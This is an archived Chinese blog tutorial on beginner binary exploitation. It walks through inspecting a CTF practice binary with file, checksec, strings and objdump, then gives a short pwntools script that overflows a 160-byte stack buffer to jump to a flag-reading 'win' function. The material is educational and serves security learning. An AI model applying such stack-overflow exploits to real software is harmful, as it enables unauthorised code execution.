---
title: PWN 入门
author: i
blog_name: Zoee
blog_url: https://i.cauchy.top/
source_url: https://i.cauchy.top/2023/03/pwn-newbie
published_at: '2023-03-08'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: 在这里学的 NTUSTISC - PWN入门基础学习【集合】 pwn训练营-2-shellcode专题 1. Vuln 栈溢出 查程序属性 1 file file_name ![[Pasted image 20230308160401.png]]
  1 checksec vuln ![[Pasted image 2023...
license: 版权归原作者所有
content_hash: sha256:0e9e564417085af145af8a203e4b2f731982963e44ce310dbb42930da984898f
---

> **原文标题**：PWN 入门
> **作者 / 博客**：i（[Zoee](https://i.cauchy.top/)）
> **原文链接**：<https://i.cauchy.top/2023/03/pwn-newbie>
> **发布日期**：2023-03-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

March 8, 2023

[#PWN](/tags/PWN/)

8 min read

目录

### 在这里学的

- [NTUSTISC - PWN入门基础学习【集合】](https://www.bilibili.com/video/BV1me4y1j7eK)
- [pwn训练营-2-shellcode专题](https://www.bilibili.com/video/BV1mV4y1f7YK/)

## 1. Vuln

#### 栈溢出

查程序属性

```shell
file file_name
```

![[Pasted image 20230308160401.png]]

```shell
checksec vuln
```

![[Pasted image 20230308160806.png]]

发现无壳 无动态链接
查字符串

```shell
 strings ./vuln | grep flag
```

![[Pasted image 20230308162125.png]]

可以发现存在文件操作

> 方便本地测试 在程序目录下构造 `flag.txt` 内存入一些自己分辨的值 比如 `flag{ahh}`

直接反汇编 检索文件打开行为

```shell
objdump -d vuln -M intel | grep open
```

![[Pasted image 20230308161545.png]]

确认存在文件打开，全部反汇编试试

```shell
 objdump -d vuln -M intel
```

定位 `fopen` 所在位置 找到可疑利用点 保存函数地址

![[Pasted image 20230308161504.png]]

#### 构造 `exp`

```
from pwn import *
p = process("./vuln")
# gdb.attach(p,"b *0x080485F8\nc")
win = 0x08048586 # 来源就是上面win函数的内存
p.sendline(cyclic(160)+p32(win)) # 程序开辟了160位的char空间 这里占满后利用缓冲区溢出 使其跳转到win函数 执行函数下内容

p.interactive() # 交互
```

#### 执行

```shell
python3 exp.py DEBUG # 调试模式
```

#### 本地测试通过 构建远程 `exp`

![[Pasted image 20230308162258.png]]

[#PWN](/tags/PWN/)
